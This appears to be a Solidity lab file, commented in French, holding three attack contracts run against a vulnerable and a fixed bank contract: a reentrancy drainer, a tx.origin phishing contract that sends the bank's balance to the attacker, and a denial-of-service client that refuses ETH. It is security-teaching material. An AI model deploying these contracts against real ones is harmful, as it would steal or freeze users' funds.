// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;

/// @notice Contrats d'attaque de laboratoire. Les mêmes sont lancés contre la
///         banque vulnérable et contre la banque corrigée.

interface IBank {
    function deposit() external payable;
    function withdraw() external;
    function payFrom(address payable to, uint256 amount) external;
}

/// Attaque 1 — Reentrancy : redemande un retrait pendant que la banque paie.
contract ReentrancyAttacker {
    IBank public immutable bank;
    uint256 public mise;

    constructor(IBank _bank) {
        bank = _bank;
    }

    function attack() external payable {
        mise = msg.value;
        bank.deposit{value: msg.value}();
        bank.withdraw();
    }

    receive() external payable {
        if (address(bank).balance >= mise) {
            bank.withdraw();
        }
    }
}

/// Attaque 3 — tx.origin : le gérant croit réclamer un cadeau ; ce contrat
/// appelle payFrom() en son nom et envoie les fonds à l'attaquant.
contract TxOriginAttacker {
    IBank public immutable bank;
    address payable public immutable attacker;

    constructor(IBank _bank) {
        bank = _bank;
        attacker = payable(msg.sender);
    }

    function claimReward() external {
        bank.payFrom(attacker, address(bank).balance);
    }
}

/// Attaque 4 — DoS : ce client refuse tout ETH (pas de receive), donc il fait
/// échouer la distribution pour tout le monde.
contract DosClient {
    IBank public immutable bank;

    constructor(IBank _bank) {
        bank = _bank;
    }

    function joinBank() external payable {
        bank.deposit{value: msg.value}();
    }
    // Pas de receive() ni fallback() : tout envoi d'ETH vers ce contrat échoue.
}
